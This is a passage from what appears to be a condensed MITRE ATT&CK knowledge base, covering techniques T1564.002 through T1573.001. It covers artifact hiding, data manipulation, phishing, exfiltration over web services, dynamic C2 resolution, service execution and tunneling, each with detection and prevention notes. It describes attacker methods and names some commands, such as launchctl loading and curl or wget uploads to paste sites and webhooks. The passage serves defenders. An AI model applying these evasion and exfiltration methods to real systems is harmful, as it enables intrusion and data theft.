Detect: Use of gsettings or direct Display Manager modifications to hide users from greeter login screen.
Prevent:
- Operating System Configuration: If the computer is domain joined, then group policy can help restrict the ability to create or hide users.
Read more: https://attack.mitre.org/techniques/T1564/002

## T1564.003: Hide Artifacts: Hidden Window
names: t1564.003; hidden window
Tactic: stealth
Adversaries may use hidden windows to conceal malicious activity from the plain sight of users. In some cases, windows that would typically be displayed when an application carries out an operation can be hidden. This may be utilized by system administrators to avoid disrupting user work environments when carrying out administrative tasks.
Adversaries may abuse these functionalities to hide otherwise visible windows from users so as not to alert the user to adversary activity on the system.
On macOS, the configurations for how applications run are listed in property list (plist) files. One of the tags in these files can be apple.awt.UIElement, which allows for Java applications to prevent the application's icon from appearing in the Dock. A common use for this is when applications run in the system tray, but don't also want to show up in the Dock.
Detect: Suspicious invocation of GUI utilities or scripts with suppressed or redirected windowing options.
Prevent:
- Execution Prevention: Limit or restrict program execution using anti-virus software.
- Limit Software Installation: Restrict the installation of software that may be abused to create hidden desktops, such as hVNC, to user groups that require it.
Read more: https://attack.mitre.org/techniques/T1564/003

## T1564.004: Hide Artifacts: NTFS File Attributes
names: t1564.004; ntfs file attributes
Tactic: stealth
Adversaries may use NTFS file attributes to hide their malicious data in order to evade detection. Every New Technology File System (NTFS) formatted partition contains a Master File Table (MFT) that maintains a record for every file/directory on the partition. Within MFT entries are file attributes, such as Extended Attributes (EA) and Data known as Alternate Data Streams (ADSs) when more than one Data attribute is present, that can be used to store arbitrary data (and even complete files).
Adversaries may store malicious data or binaries in file attribute metadata instead of directly in files. This may be done to evade some defenses, such as static indicator scanning tools and anti-virus.
Detect: Suspicious use of NTFS file attributes such as Alternate Data Streams (ADS) or Extended Attributes (EA) to hide data.
Prevent:
- Restrict File and Directory Permissions: Consider adjusting read and write permissions for NTFS EA, though this should be tested to ensure routine OS operations are not impeded.
Read more: https://attack.mitre.org/techniques/T1564/004

## T1564.005: Hide Artifacts: Hidden File System
names: t1564.005; hidden file system
Tactic: stealth
Adversaries may use a hidden file system to conceal malicious activity from users and security tools. File systems provide a structure to store and access data from physical storage. Typically, a user engages with a file system through applications that allow them to access files and directories, which are an abstraction from their physical location (ex: disk sector). Standard file systems include FAT, NTFS, ext4, and APFS. File systems can also contain other structures, such as the Volume Boot Record (VBR) and Master File Table (MFT) in NTFS.
Detect: Unusual mounting of loopback or pseudo file systems not aligned with legitimate administrative activity.
Read more: https://attack.mitre.org/techniques/T1564/005

## T1564.006: Hide Artifacts: Run Virtual Instance
names: t1564.006; run virtual instance
Tactic: stealth
Adversaries may carry out malicious operations using a virtual instance to avoid detection. A wide variety of virtualization technologies exist that allow for the emulation of a computer or computing environment. By running malicious code inside of a virtual instance, adversaries can hide artifacts associated with their behavior from security tools that are unable to monitor activity inside the virtual instance. Additionally, depending on the virtual networking implementation (ex: bridged adapter), network traffic generated by the virtual instance can be difficult to trace back to the compromised host as the IP address and hostname might not match known values.
Detect: Execution of QEMU, KVM, or VirtualBox processes with unusual flags (e.g., '-nographic', '-snapshot').
Prevent:
- Disable or Remove Feature or Program: Disable native virtualization technologies such as Hyper-V if not necessary within a given environment.
- Audit: Periodically audit virtual machines for abnormalities.
- Execution Prevention: Use application control to mitigate installation and use of unapproved virtualization software.
Read more: https://attack.mitre.org/techniques/T1564/006

## T1564.007: Hide Artifacts: VBA Stomping
names: t1564.007; vba stomping
Tactic: stealth
Adversaries may hide malicious Visual Basic for Applications (VBA) payloads embedded within MS Office documents by replacing the VBA source code with benign data.
MS Office documents with embedded VBA content store source code inside of module streams. Each module stream has a PerformanceCache that stores a separate compiled version of the VBA source code known as p-code. The p-code is executed when the MS Office version specified in the _VBA_PROJECT stream (which contains the version-dependent description of the VBA project) matches the version of the host MS Office application.
Detect: Execution of Wine or LibreOffice macros with inconsistent VBA metadata.
Prevent:
- Disable or Remove Feature or Program: Turn off or restrict access to unneeded VB components.
Read more: https://attack.mitre.org/techniques/T1564/007

## T1564.008: Hide Artifacts: Email Hiding Rules
names: t1564.008; email hiding rules
Tactic: stealth
Adversaries may use email rules to hide inbound emails in a compromised user's mailbox. Many email clients allow users to create inbox rules for various email functions, including moving emails to other folders, marking emails as read, or deleting emails. Rules may be created or modified within email clients or through external features such as the New-InboxRule or Set-InboxRule PowerShell cmdlets on Windows systems.
Adversaries may utilize email rules within a compromised user's mailbox to delete and/or move emails to less noticeable folders. Adversaries may do this to hide security alerts, C2 communication, or responses to Internal Spearphishing emails sent from the compromised account.
Detect: Rule manipulation through local email clients (e.g., Evolution, Thunderbird) or server-side filtering scripts (e.g., sieve) creating conditions to move or discard emails with security-related keywords.
Prevent:
- Audit: Enterprise email solutions may have monitoring mechanisms that may include the ability to audit inbox rules on a regular basis.
Read more: https://attack.mitre.org/techniques/T1564/008

## T1564.009: Hide Artifacts: Resource Forking
names: t1564.009; resource forking
Tactic: stealth
Adversaries may abuse resource forks to hide malicious code or executables to evade detection and bypass security applications. A resource fork provides applications a structured way to store resources such as thumbnail images, menu definitions, icons, dialog boxes, and code. Usage of a resource fork is identifiable when displaying a file’s extended attributes, using ls -l@ or xattr -l commands. Resource forks have been deprecated and replaced with the application bundle structure. Non-localized resources are placed at the top level directory of an application bundle, while localized resources are placed in the /Resources folder.
Detect: Unexpected creation or modification of files with com.apple.ResourceFork extended attributes containing unusually large or non-standard data.
Prevent:
- Application Developer Guidance: Configure applications to use the application bundle structure which leverages the /Resources folder location.
Read more: https://attack.mitre.org/techniques/T1564/009

## T1564.010: Hide Artifacts: Process Argument Spoofing
names: t1564.010; process argument spoofing
Tactic: stealth
Adversaries may attempt to hide process command-line arguments by overwriting process memory. Process command-line arguments are stored in the process environment block (PEB), a data structure used by Windows to store various information about/used by a process. The PEB includes the process command-line arguments that are referenced when executing the process. When a process is created, defensive tools/sensors that monitor process creations may retrieve the process arguments from the PEB.
Detect: Inconsistencies between process command-line arguments logged at creation time and subsequent process behavior.
Read more: https://attack.mitre.org/techniques/T1564/010

## T1564.011: Hide Artifacts: Ignore Process Interrupts
names: t1564.011; ignore process interrupts
Tactic: stealth
Adversaries may evade defensive mechanisms by executing commands that hide from process interrupt signals. Many operating systems use signals to deliver messages to control process behavior. Command interpreters often include specific commands/flags that ignore errors and other hangups, such as when the user of the active session logs off. These interrupt signals may also be used by defensive tools and/or analysts to pause or terminate specified running processes.
Adversaries may invoke processes using nohup, PowerShell -ErrorAction SilentlyContinue, or similar commands that may be immune to hangups. This may enable malicious commands and malware to continue execution through system events that would otherwise terminate its execution, such as users logging off or the termination of its C2 network connection.
Detect: Execution of processes using nohup or shell redirection to ignore SIGHUP and continue running after session termination.
Read more: https://attack.mitre.org/techniques/T1564/011

## T1564.012: Hide Artifacts: File/Path Exclusions
names: t1564.012; file/path exclusions
Tactic: stealth
Adversaries may attempt to hide their file-based artifacts by writing them to specific folders or file names excluded from antivirus (AV) scanning and other defensive capabilities. AV and other file-based scanners often include exclusions to optimize performance as well as ease installation and legitimate use of applications. These exclusions may be contextual (e.g., scans are only initiated in response to specific triggering events/alerts), but are also often hardcoded strings referencing specific folders and/or files assumed to be trusted and legitimate.
Detect: Adversaries writing or moving payloads into directories configured as AV/EDR exclusion paths (e.g., /tmp, /var/lib, or custom directories from auditd exclusion rules).
Prevent:
- Antivirus/Antimalware: Review and audit file/folder exclusions, and limit scope of exclusions to only what is required where possible.
- Application Developer Guidance: Application developers should consider limiting the requirements for custom or otherwise difficult to manage file/folder exclusions.
Read more: https://attack.mitre.org/techniques/T1564/012

## T1564.013: Hide Artifacts: Bind Mounts
names: t1564.013; bind mounts
Tactic: stealth
Adversaries may abuse bind mounts on file structures to hide their activity and artifacts from native utilities. A bind mount maps a directory or file from one location on the filesystem to another, similar to a shortcut on Windows. It’s commonly used to provide access to specific files or directories across different environments, such as inside containers or chroot environments, and requires sudo access.
Detect: Abuse of bind mounts to obscure process directories.
Read more: https://attack.mitre.org/techniques/T1564/013

## T1564.014: Hide Artifacts: Extended Attributes
names: t1564.014; extended attributes
Tactic: stealth
Adversaries may abuse extended attributes (xattrs) on macOS and Linux to hide their malicious data in order to evade detection. Extended attributes are key-value pairs of file and directory metadata used by both macOS and Linux. They are not visible through standard tools like Finder, ls, or cat and require utilities such as xattr (macOS) or getfattr (Linux) for inspection. Operating systems and applications use xattrs for tagging, integrity checks, and access control. On Linux, xattrs are organized into namespaces such as user. (user permissions), trusted. (root permissions), security., and system., each with specific permissions. On macOS, xattrs are flat strings without namespace prefixes, commonly prefixed with com.apple.* (e.g., com.apple.quarantine, com.apple.metadata:_kMDItemUserTags) and used by system features like Gatekeeper and Spotlight.
Detect: Abuse of extended attributes (xattrs) to embed hidden payloads into legitimate files.
Prevent:
- Behavior Prevention on Endpoint: During artifact review, packaging, or deployment stages, scan extended attributes alongside file contents to detect hidden payloads, obfuscated data, or suspicious attribute keys that may indicate malicious behavior.
Read more: https://attack.mitre.org/techniques/T1564/014

## T1565: Data Manipulation
names: t1565; data manipulation
Tactic: impact
Adversaries may insert, delete, or manipulate data in order to influence external outcomes or hide activity, thus threatening the integrity of the data. By manipulating data, adversaries may attempt to affect a business process, organizational understanding, or decision making.
The type of modification and the impact it will have depends on the target application and process as well as the goals and objectives of the adversary. For complex systems, an adversary would likely need special expertise and possibly access to specialized software related to the system that would typically be gained through a prolonged information gathering campaign in order to have the desired impact.
Detect: Detect unauthorized manipulation of log files, database entries, or system configuration files through auditd and syslog.
Prevent:
- Encrypt Sensitive Information: Consider encrypting important information to reduce an adversary’s ability to perform tailored data modifications.
- Remote Data Storage: Consider implementing IT disaster recovery plans that contain procedures for taking regular data backups that can be used to restore organizational data.
- Network Segmentation: Identify critical business and system processes that may be targeted by adversaries and work to isolate and secure those systems against unauthorized access and tampering.
- Restrict File and Directory Permissions: Ensure least privilege principles are applied to important information resources to reduce exposure to data manipulation risk.
Read more: https://attack.mitre.org/techniques/T1565

## T1565.001: Data Manipulation: Stored Data Manipulation
names: t1565.001; stored data manipulation
Tactic: impact
Adversaries may insert, delete, or manipulate data at rest in order to influence external outcomes or hide activity, thus threatening the integrity of the data. By manipulating stored data, adversaries may attempt to affect a business process, organizational understanding, and decision making.
Stored data could include a variety of file formats, such as Office files, databases, stored emails, and custom file formats. The type of modification and the impact it will have depends on the type of data as well as the goals and objectives of the adversary. For complex systems, an adversary would likely need special expertise and possibly access to specialized software related to the system that would typically be gained through a prolonged information gathering campaign in order to have the desired impact.
Detect: Detect suspicious file creation, modification, or deletion in stored data directories (e.g., /var/lib/mysql/, /var/log/, mail spools).
Prevent:
- Restrict File and Directory Permissions: Ensure least privilege principles are applied to important information resources to reduce exposure to data manipulation risk.
- Remote Data Storage: Consider implementing IT disaster recovery plans that contain procedures for taking regular data backups that can be used to restore organizational data.
- Encrypt Sensitive Information: Consider encrypting important information to reduce an adversary’s ability to perform tailored data modifications.
Read more: https://attack.mitre.org/techniques/T1565/001

## T1565.002: Data Manipulation: Transmitted Data Manipulation
names: t1565.002; transmitted data manipulation
Tactic: impact
Adversaries may alter data en route to storage or other systems in order to manipulate external outcomes or hide activity, thus threatening the integrity of the data. By manipulating transmitted data, adversaries may attempt to affect a business process, organizational understanding, and decision making.
Manipulation may be possible over a network connection or between system processes where there is an opportunity deploy a tool that will intercept and change information. The type of modification and the impact it will have depends on the target transmission mechanism as well as the goals and objectives of the adversary. For complex systems, an adversary would likely need special expertise and possibly access to specialized software related to the system that would typically be gained through a prolonged information gathering campaign in order to have the desired impact.
Detect: Detect alterations of transmitted data via monitoring syscalls (send, recv, write) or middleware interception.
Prevent:
- Encrypt Sensitive Information: Encrypt all important data flows to reduce the impact of tailored modifications on data in transit.
Read more: https://attack.mitre.org/techniques/T1565/002

## T1565.003: Data Manipulation: Runtime Data Manipulation
names: t1565.003; runtime data manipulation
Tactic: impact
Adversaries may modify systems in order to manipulate the data as it is accessed and displayed to an end user, thus threatening the integrity of the data. By manipulating runtime data, adversaries may attempt to affect a business process, organizational understanding, and decision making.
Detect: Detect runtime manipulation by monitoring system calls for modifications to shared libraries, ELF binaries, or environment variables that affect how data is displayed.
Prevent:
- Network Segmentation: Identify critical business and system processes that may be targeted by adversaries and work to isolate and secure those systems against unauthorized access and tampering.
- Restrict File and Directory Permissions: Prevent critical business and system processes from being replaced, overwritten, or reconfigured to load potentially malicious code.
Read more: https://attack.mitre.org/techniques/T1565/003

## T1566: Phishing
names: t1566; phishing
Tactic: initial access
Adversaries may send phishing messages to gain access to victim systems. All forms of phishing are electronically delivered social engineering. Phishing can be targeted, known as spearphishing. In spearphishing, a specific individual, company, or industry will be targeted by the adversary. More generally, adversaries can conduct non-targeted phishing, such as in mass malware spam campaigns.
Detect: Monitor for malicious payload delivery through phishing where attachments or URLs in email clients (e.g., Thunderbird, mutt) result in unusual file creation or outbound network connections.
Prevent:
- Audit: Perform audits or scans of systems, permissions, insecure software, insecure configurations, etc. to identify potential weaknesses.
- Network Intrusion Prevention: Network intrusion prevention systems and systems designed to scan and remove malicious email attachments or links can be used to block activity.
- Software Configuration: Use anti-spoofing and email authentication mechanisms to filter messages based on validity checks of the sender domain (using SPF) and integrity of messages (using DKIM).
- Restrict Web-Based Content: Determine if certain websites or attachment types (ex: .scr, .exe, .pif, .cpl, etc.) that can be used for phishing are necessary for business operations and consider blocking access if activity cannot be monitored well or if it poses a significant risk.
Read more: https://attack.mitre.org/techniques/T1566

## T1566.001: Phishing: Spearphishing Attachment
names: t1566.001; spearphishing attachment; spearphishing
Tactic: initial access
Adversaries may send spearphishing emails with a malicious attachment in an attempt to gain access to victim systems. Spearphishing attachment is a specific variant of spearphishing. Spearphishing attachment is different from other forms of spearphishing in that it employs the use of malware attached to an email. All forms of spearphishing are electronically delivered social engineering targeted at a specific individual, company, or industry. In this scenario, adversaries attach a file to the spearphishing email and usually rely upon User Execution to gain execution. Spearphishing may also involve social engineering techniques, such as posing as a trusted source.
Detect: Phishing attachments executed on Linux systems are detected by linking email logs to file creation in mail directories and subsequent suspicious process execution.
Prevent:
- Antivirus/Antimalware: Anti-virus can also automatically quarantine suspicious files.
- User Account Management: Apply user account management principles to limit permissions for accounts interacting with email attachments, ensuring that only necessary accounts have the ability to open or execute files.
- Audit: Enable auditing and monitoring for email attachments and file transfers to detect and investigate suspicious activity.
- Network Intrusion Prevention: Network intrusion prevention systems and systems designed to scan and remove malicious email attachments can be used to block activity.
Read more: https://attack.mitre.org/techniques/T1566/001

## T1566.002: Phishing: Spearphishing Link
names: t1566.002; spearphishing link
Tactic: initial access
Adversaries may send spearphishing emails with a malicious link in an attempt to gain access to victim systems. Spearphishing with a link is a specific variant of spearphishing. It is different from other forms of spearphishing in that it employs the use of links to download malware contained in email, instead of attaching malicious files to the email itself, to avoid defenses that may inspect email attachments. Spearphishing may also involve social engineering techniques, such as posing as a trusted source.
Detect: Detection of spearphishing links through mail logs and browser activity.
Prevent:
- Software Configuration: Use anti-spoofing and email authentication mechanisms to filter messages based on validity checks of the sender domain (using SPF) and integrity of messages (using DKIM).
- Restrict Web-Based Content: Determine if certain websites that can be used for spearphishing are necessary for business operations and consider blocking access if activity cannot be monitored well or if it poses a significant risk.
- Audit: Audit applications and their permissions to ensure access to data and resources are limited based upon necessity and principle of least privilege.
- User Account Management: Azure AD Administrators apply limitations upon the ability for users to grant consent to unfamiliar or unverified third-party applications.
Read more: https://attack.mitre.org/techniques/T1566/002

## T1566.003: Phishing: Spearphishing via Service
names: t1566.003; spearphishing via service
Tactic: initial access
Adversaries may send spearphishing messages via third-party services in an attempt to gain access to victim systems. Spearphishing via service is a specific variant of spearphishing. It is different from other forms of spearphishing in that it employs the use of third party services rather than directly via enterprise email channels.
Detect: Use of non-enterprise email or messaging services in Thunderbird, Evolution, or browsers leading to suspicious file downloads and subsequent execution.
Prevent:
- User Training: Users can be trained to identify social engineering techniques and spearphishing messages with malicious links.
- User Account Management: Enforce strict user account management policies on third-party service accounts to control access and limit privileges.
- Antivirus/Antimalware: Anti-virus can also automatically quarantine suspicious files.
- Restrict Web-Based Content: Determine if certain social media sites, personal webmail services, or other service that can be used for spearphishing is necessary for business operations and consider blocking access if activity cannot be monitored well or if it poses a significant risk.
Read more: https://attack.mitre.org/techniques/T1566/003

## T1566.004: Phishing: Spearphishing Voice
names: t1566.004; spearphishing voice
Tactic: initial access
Adversaries may use voice communications to ultimately gain access to victim systems. Spearphishing voice is a specific variant of spearphishing. It is different from other forms of spearphishing in that it employs the use of manipulating a user into providing access to systems through a phone call or other forms of voice communications. Spearphishing frequently involves social engineering techniques, such as posing as a trusted source (ex: Impersonation) and/or creating a sense of urgency or alarm for the recipient.
Detect: Audit VoIP/SIP logs for suspicious outbound calls or call setup messages to unusual endpoints.
Prevent:
- User Training: Users can be trained to identify and report social engineering techniques and spearphishing attempts, while also being suspicious of and verifying the identify of callers.
Read more: https://attack.mitre.org/techniques/T1566/004

## T1567: Exfiltration Over Web Service
names: t1567; exfiltration over web service
Tactic: exfiltration
Adversaries may use an existing, legitimate external Web service to exfiltrate data rather than their primary command and control channel. Popular Web services acting as an exfiltration mechanism may give a significant amount of cover due to the likelihood that hosts within a network are already communicating with them prior to compromise. Firewall rules may also already exist to permit traffic to these services.
Web service providers also commonly use SSL/TLS encryption, giving adversaries an added level of protection.
Detect: Processes (tar, curl, python scripts) accessing large file sets and initiating outbound HTTPS POST requests with payload sizes inconsistent with baseline activity.
Prevent:
- Restrict Web-Based Content: Web proxies can be used to enforce an external network communication policy that prevents use of unauthorized external services.
- Data Loss Prevention: Data loss prevention can be detect and block sensitive data being uploaded to web services via web browsers.
Read more: https://attack.mitre.org/techniques/T1567

## T1567.001: Exfiltration Over Web Service: Exfiltration to Code Repository
names: t1567.001; exfiltration to code repository
Tactic: exfiltration
Adversaries may exfiltrate data to a code repository rather than over their primary command and control channel. Code repositories are often accessible via an API (ex: https://api.github.com). Access to these APIs is often over HTTPS, which gives the adversary an additional level of protection.
Exfiltration to a code repository can also provide a significant amount of cover to the adversary if it is a popular service already used by hosts within the network.
Detect: Processes like git, curl, or python scripts executing commands that package files (tar, gzip) followed by HTTPS uploads to code repository endpoints.
Prevent:
- Restrict Web-Based Content: Web proxies can be used to enforce an external network communication policy that prevents use of unauthorized external services.
Read more: https://attack.mitre.org/techniques/T1567/001

## T1567.002: Exfiltration Over Web Service: Exfiltration to Cloud Storage
names: t1567.002; exfiltration to cloud storage
Tactic: exfiltration
Adversaries may exfiltrate data to a cloud storage service rather than over their primary command and control channel. Cloud storage services allow for the storage, edit, and retrieval of data from a remote cloud storage server over the Internet.
Examples of cloud storage services include Dropbox and Google Docs. Exfiltration to these cloud storage services can provide a significant amount of cover to the adversary if hosts within the network are already communicating with the service.
Detect: Processes such as curl, wget, rclone, or custom scripts executing uploads to cloud storage endpoints.
Prevent:
- Restrict Web-Based Content: Web proxies can be used to enforce an external network communication policy that prevents use of unauthorized external services.
Read more: https://attack.mitre.org/techniques/T1567/002

## T1567.003: Exfiltration Over Web Service: Exfiltration to Text Storage Sites
names: t1567.003; exfiltration to text storage sites
Tactic: exfiltration
Adversaries may exfiltrate data to text storage sites instead of their primary command and control channel. Text storage sites, such as pastebin.com, are commonly used by developers to share code and other information.
Text storage sites are often used to host malicious code for C2 communication (e.g., Stage Capabilities), but adversaries may also use these sites to exfiltrate collected data. Furthermore, paid features and encryption options may allow adversaries to conceal and store data more securely.
**Note:** This is distinct from Exfiltration to Code Repository, which highlights access to code repositories via APIs.
Detect: Use of curl, wget, or custom scripts to POST data to pastebin-like services.
Prevent:
- Restrict Web-Based Content: Web proxies can be used to enforce an external network communication policy that prevents use of unauthorized external services.
Read more: https://attack.mitre.org/techniques/T1567/003

## T1567.004: Exfiltration Over Web Service: Exfiltration Over Webhook
names: t1567.004; exfiltration over webhook
Tactic: exfiltration
Adversaries may exfiltrate data to a webhook endpoint rather than over their primary command and control channel. Webhooks are simple mechanisms for allowing a server to push data over HTTP/S to a client without the need for the client to continuously poll the server. Many public and commercial services, such as Discord, Slack, and webhook.site, support the creation of webhook endpoints that can be used by other services, such as Github, Jira, or Trello. When changes happen in the linked services (such as pushing a repository update or modifying a ticket), these services will automatically post the data to the webhook endpoint for use by the consuming application.
Detect: Processes such as curl, wget, or custom scripts initiating POST requests to webhook endpoints with encoded or bulk data.
Prevent:
- Data Loss Prevention: Data loss prevention can be detect and block sensitive data being uploaded to web services via web browsers.
Read more: https://attack.mitre.org/techniques/T1567/004

## T1568: Dynamic Resolution
names: t1568; dynamic resolution
Tactic: command and control
Adversaries may dynamically establish connections to command and control infrastructure to evade common detections and remediations. This may be achieved by using malware that shares a common algorithm with the infrastructure the adversary uses to receive the malware's communications. These calculations can be used to dynamically adjust parameters such as the domain name, IP address, or port number the malware uses for command and control.
Adversaries may use dynamic resolution for the purpose of Fallback Channels. When contact is lost with the primary command and control server malware may employ dynamic resolution as a means to reestablishing command and control.
Detect: Monitor /var/log/audit/audit.log and DNS resolver logs for repeated failed lookups or connections to high-entropy domain names.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
- Restrict Web-Based Content: In some cases a local DNS sinkhole may be used to help prevent behaviors associated with dynamic resolution.
Read more: https://attack.mitre.org/techniques/T1568

## T1568.001: Dynamic Resolution: Fast Flux DNS
names: t1568.001; fast flux dns
Tactic: command and control
Adversaries may use Fast Flux DNS to hide a command and control channel behind an array of rapidly changing IP addresses linked to a single domain resolution. This technique uses a fully qualified domain name, with multiple IP addresses assigned to it which are swapped with high frequency, using a combination of round robin IP addressing and short Time-To-Live (TTL) for a DNS resource record.
The simplest, "single-flux" method, involves registering and de-registering an address as part of the DNS A (address) record list for a single DNS name. These registrations have a five-minute average lifespan, resulting in a constant shuffle of IP address resolution.
Detect: Monitor resolver logs and auditd events for domains resolving to a rotating set of IPs within very short TTL intervals.
Read more: https://attack.mitre.org/techniques/T1568/001

## T1568.002: Dynamic Resolution: Domain Generation Algorithms
names: t1568.002; domain generation algorithms
Tactic: command and control
Adversaries may make use of Domain Generation Algorithms (DGAs) to dynamically identify a destination domain for command and control traffic rather than relying on a list of static IP addresses or domains. This has the advantage of making it much harder for defenders to block, track, or take over the command and control channel, as there potentially could be thousands of domains that malware can check for instructions.
Detect: Identify processes issuing repeated DNS queries to random-looking domains with abnormal entropy or word concatenations.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
- Restrict Web-Based Content: In some cases a local DNS sinkhole may be used to help prevent DGA-based command and control at a reduced cost.
Read more: https://attack.mitre.org/techniques/T1568/002

## T1568.003: Dynamic Resolution: DNS Calculation
names: t1568.003; dns calculation
Tactic: command and control
Adversaries may perform calculations on addresses returned in DNS results to determine which port and IP address to use for command and control, rather than relying on a predetermined port number or the actual returned IP address. An IP and/or port number calculation can be used to bypass egress filtering on a C2 channel.
One implementation of DNS Calculation is to take the first three octets of an IP address in a DNS response and use those values to calculate the port for command and control traffic.
Detect: Inspect resolver and audit logs for processes initiating outbound connections to ports calculated from DNS response IPs.
Read more: https://attack.mitre.org/techniques/T1568/003

## T1569: System Services
names: t1569; system services
Tactic: execution
Adversaries may abuse system services or daemons to execute commands or programs. Adversaries can execute malicious content by interacting with or creating services either locally or remotely. Many services are set to run at boot, which can aid in achieving persistence (Create or Modify System Process), but adversaries can also abuse services for one-time or temporary execution.
Detect: Detect unusual invocations of systemctl, service, or init scripts creating or modifying daemons.
Prevent:
- Privileged Account Management: Ensure that permissions disallow services that run at a higher permissions level from being created or interacted with by a user with a lower permission level.
- User Account Management: Prevent users from installing their own launch agents or launch daemons.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to block processes created by PsExec from running.
- Restrict File and Directory Permissions: Ensure that high permission level service binaries cannot be replaced or modified by users with a lower permission level.
Read more: https://attack.mitre.org/techniques/T1569

## T1569.001: System Services: Launchctl
names: t1569.001
Tactic: execution
Adversaries may abuse launchctl to execute commands or programs. Launchctl interfaces with launchd, the service management framework for macOS. Launchctl supports taking subcommands on the command-line, interactively, or even redirected from standard input.
Adversaries use launchctl to execute commands and programs as Launch Agents or Launch Daemons. Common subcommands include: launchctl load,launchctl unload, and launchctl start. Adversaries can use scripts or manually run the commands launchctl load -w "%s/Library/LaunchAgents/%s" or /bin/launchctl load to execute Launch Agents or Launch Daemons.
Detect: Abuse of launchctl to execute or manage Launch Agents and Daemons.
Prevent:
- User Account Management: Prevent users from installing their own launch agents or launch daemons.
Read more: https://attack.mitre.org/techniques/T1569/001

## T1569.002: System Services: Service Execution
names: t1569.002; service execution
Tactic: execution
Adversaries may abuse the Windows service control manager to execute malicious commands or payloads. The Windows service control manager (services.exe) is an interface to manage and manipulate services. The service control manager is accessible to users via GUI components as well as system utilities such as sc.exe and Net.
PsExec can also be used to execute commands or payloads via a temporary Windows service created through the service control manager API. Tools such as PsExec and sc.exe can accept remote servers as arguments and may be used to conduct remote execution.
Adversaries may leverage these mechanisms to execute malicious content. This can be done by either executing a new or modified service. This technique is the execution used in conjunction with Windows Service during service persistence or privilege escalation.
Detect: Detection focuses on abnormal service executions initiated via service control manager APIs, sc.exe, net.exe, or PsExec creating temporary services.
Prevent:
- Privileged Account Management: Ensure that permissions disallow services that run at a higher permissions level from being created or interacted with by a user with a lower permission level.
- Behavior Prevention on Endpoint: On Windows 10, enable Attack Surface Reduction (ASR) rules to block processes created by PsExec from running.
- Restrict File and Directory Permissions: Ensure that high permission level service binaries cannot be replaced or modified by users with a lower permission level.
Read more: https://attack.mitre.org/techniques/T1569/002

## T1569.003: System Services: Systemctl
names: t1569.003
Tactic: execution
Adversaries may abuse systemctl to execute commands or programs. Systemctl is the primary interface for systemd, the Linux init system and service manager. Typically invoked from a shell, Systemctl can also be integrated into scripts or applications.
Adversaries may use systemctl to execute commands or programs as Systemd Services. Common subcommands include: systemctl start, systemctl stop, systemctl enable, systemctl disable, and systemctl status.
Detect: Abuse of systemctl to execute commands or manage systemd services.
Prevent:
- User Account Management: Limit user access to systemctl to only users who have a legitimate need.
Read more: https://attack.mitre.org/techniques/T1569/003

## T1570: Lateral Tool Transfer
names: t1570; lateral tool transfer
Tactic: lateral movement
Adversaries may transfer tools or other files between systems in a compromised environment. Once brought into the victim environment (i.e., Ingress Tool Transfer) files may then be copied from one system to another to stage adversary tools or other files over the course of an operation.
Adversaries may copy files between internal victim systems to support lateral movement using inherent file sharing protocols such as file sharing over SMB/Windows Admin Shares to connected network shares or with authenticated connections via Remote Desktop Protocol.
Files can also be transferred using native or otherwise present tools on the victim system, such as scp, rsync, curl, sftp, and ftp. In some cases, adversaries may be able to leverage Web Services such as Dropbox or OneDrive to copy files from one machine to another via shared, automatically synced folders.
Detect: Monitor scp, rsync, curl, sftp, or ftp processes initiating transfers to internal systems combined with file creation events in unusual directories.
Prevent:
- Filter Network Traffic: Consider using the host firewall to restrict file sharing communications such as SMB.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware or unusual data transfer over known tools and protocols like FTP can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1570

## T1571: Non-Standard Port
names: t1571; non-standard port
Tactic: command and control
Adversaries may communicate using a protocol and port pairing that are typically not associated (for example, HTTPS over port 8088 or port 587 as opposed to the traditional port 443). Adversaries may make changes to the standard port used by a protocol to bypass filtering or muddle analysis/parsing of network data.
Adversaries may also make changes to victim systems to abuse non-standard ports. For example, Registry keys and other configuration settings can be used to modify protocol and port pairings.
Detect: Unusual daemons or user processes binding/listening on ports outside of standard ranges, or initiating client connections using mismatched protocol/port pairings.
Prevent:
- Network Segmentation: Properly configure firewalls and proxies to limit outgoing traffic to only necessary ports for that particular network segment.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1571

## T1572: Protocol Tunneling
names: t1572; protocol tunneling
Tactic: command and control
Adversaries may tunnel network communications to and from a victim system within a separate protocol to avoid detection/network filtering and/or enable access to otherwise unreachable systems. Tunneling involves explicitly encapsulating a protocol within another. This behavior may conceal malicious traffic by blending in with existing traffic and/or provide an outer layer of encryption (similar to a VPN). Tunneling could also enable routing of network packets that would otherwise not reach their intended destination, such as SMB, RDP, or other traffic that would be filtered by network appliances or not routed over the Internet.
There are various means to encapsulate a protocol within another protocol. For example, adversaries may perform SSH tunneling (also known as SSH port forwarding), which involves forwarding arbitrary data over an encrypted SSH tunnel.
Detect: sshd, socat, or custom binaries initiating port forwarding or encapsulating traffic (e.g., RDP, SMB) through SSH or HTTP.
Prevent:
- Filter Network Traffic: Consider filtering network traffic to untrusted or known bad domains and resources.
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
Read more: https://attack.mitre.org/techniques/T1572

## T1573: Encrypted Channel
names: t1573; encrypted channel
Tactic: command and control
Adversaries may employ an encryption algorithm to conceal command and control traffic rather than relying on any inherent protections provided by a communication protocol. Despite the use of a secure algorithm, these implementations may be vulnerable to reverse engineering if secret keys are encoded and/or generated within malware samples/configuration files.
Detect: Processes like curl, wget, python, socat, or custom binaries initiating TLS/SSL sessions to non-standard destinations.
Prevent:
- Network Intrusion Prevention: Network intrusion detection and prevention systems that use network signatures to identify traffic for specific adversary malware can be used to mitigate activity at the network level.
- SSL/TLS Inspection: SSL/TLS inspection can be used to see the contents of encrypted sessions to look for network-based indicators of malware communication protocols.
Read more: https://attack.mitre.org/techniques/T1573

## T1573.001: Encrypted Channel: Symmetric Cryptography
names: t1573.001; symmetric cryptography
Tactic: command and control
